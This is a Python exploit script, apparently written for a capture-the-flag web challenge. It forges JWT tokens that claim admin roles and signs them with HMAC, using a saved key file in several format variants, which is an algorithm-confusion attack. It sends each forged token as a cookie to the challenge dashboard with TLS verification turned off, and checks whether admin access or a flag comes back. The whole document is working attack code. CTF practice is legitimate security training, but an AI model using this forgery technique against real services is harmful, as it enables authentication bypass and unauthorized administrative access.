# forge_and_test.py
import hmac, hashlib, base64, json, urllib.request, ssl, re

def b64url(data):
    if isinstance(data, str): data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

header = {"alg": "HS256", "typ": "JWT"}
payload = {"name": "admin", "id": 1, "role": "admin", "exp": 1999999999}
# also try questnight because the JS checks for it
payloads = [
    {"name": "admin", "id": 1, "role": "admin", "exp": 1999999999},
    {"name": "admin", "id": 1, "role": "questnight", "exp": 1999999999},
    {"name": "nobody", "id": 1, "role": "nobody", "exp": 1999999999},
]

h = b64url(json.dumps(header, separators=(',',':')))

# Load the exact key bytes you just saved
with open("exact_key.bin", "rb") as f:
    exact = f.read()

variants = {
    "exact": exact,
    "exact_rstrip": exact.rstrip(),
    "exact_lf": exact.replace(b"\r\n", b"\n"),
    "exact_crlf": exact.replace(b"\n", b"\r\n"),
    "exact_no_final": exact.rstrip(b"\n\r"),
    "body_only": re.sub(rb'-----.*?-----|\s+', b'', exact),
}

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

for pname, payload in enumerate(payloads):
    p = b64url(json.dumps(payload, separators=(',',':')))
    si = f"{h}.{p}".encode()
    for vname, key in variants.items():
        sig = hmac.new(key, si, hashlib.sha256).digest()
        token = f"{h}.{p}.{b64url(sig)}"
        req = urllib.request.Request(
            "http://challenge.tcshackquest.com:22299/dashboard",
            headers={"Cookie": f"token={token}"}
        )
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=5) as r:
                body = r.read().decode(errors="replace")
                if "Welcome, admin" in body or "Welcome, questnight" in body or "HQ11{" in body:
                    print("=== SUCCESS ===")
                    print("payload:", payload)
                    print("variant:", vname)
                    print("token:", token)
                    print(body[:800])
                    open("SUCCESS.html", "w").write(body)
                    exit(0)
                else:
                    print(f"[{pname}/{vname}] 200 but not admin")
        except urllib.error.HTTPError as e:
            print(f"[{pname}/{vname}] {e.code}")